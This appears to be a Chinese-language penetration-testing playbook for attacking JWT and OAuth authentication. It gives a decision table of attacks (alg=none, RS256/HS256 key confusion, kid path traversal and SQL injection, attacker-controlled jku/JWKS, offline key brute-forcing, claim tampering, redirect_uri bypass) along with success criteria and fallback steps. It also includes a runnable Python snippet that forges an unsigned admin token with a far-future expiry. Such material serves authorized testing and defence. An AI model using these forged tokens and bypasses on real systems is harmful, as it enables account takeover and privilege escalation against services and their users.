## 决策表

| 现象 | 走哪条 | 期望观察 |
| --- | --- | --- |
| 头里 `alg` 可改 | `none` / 算法混淆 | 服务端接受了无签名或换算法令牌 |
| 有公钥 / JWKS 端点 | RS256→HS256 混淆 | 用公钥当 HMAC 密钥可通过验签 |
| `kid` 可控 | 路径穿越 / 注入 | 读到已知文件或 SQL 报错 |
| 有 `jwk` / `jku` 头 | 指向自建 JWKS | 服务端拉取并采信 |
| 密钥弱（HS256） | 字典离线爆破 | 命中原密钥 |
| 声明校验缺失 | 改 `role`/`sub`/`exp` | 权限变化或过期令牌仍有效 |
| 有 OAuth 回调 | `redirect_uri` 绕过 | code/token 落到外部域 |

## 最小可执行串

```bash
# 解码（只看不验）
python - <<'PY'
import base64,json,sys
t=sys.argv[1] if len(sys.argv)>1 else "TOKEN"
h,p,s=t.split('.')
d=lambda x: json.loads(base64.urlsafe_b64decode(x+'='*(-len(x)%4)))
print(json.dumps(d(h),indent=2)); print(json.dumps(d(p),indent=2))
PY

# alg=none
python - <<'PY'
import base64,json
b=lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
h=b({"alg":"none","typ":"JWT"}); p=b({"sub":"admin","role":"admin","exp":4102444800})
print(f"{h}.{p}.")
PY
```

## 判据

- `hit`：改过的令牌请求返回 200 且带高权数据；原始令牌对同一接口返回 403/401
- 假点：服务端只返回自己的资料（说明 `sub` 被会话覆盖），或令牌被网关签名校验拦下
- `none` 算法被拒但报错信息不同 → 记录网关/应用两层的判定差异
- 爆破：字典命中后必须用命中密钥重新签名并请求成功才算真

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 所有篡改都 401 | 检查是否有独立会话绑定（IP/UA/JTI），先复现正常请求 |
| 签名密钥轮换 | 用 JWKS 的 `kid` 对齐，别拿旧密钥 |
| 只有内网可访问 | 记录为内部面，转 `rift-recon` 找可达前置 |
| 回调被白名单拦 | 试路径拼接、子域、开放重定向链（见 `oauth.md`） |
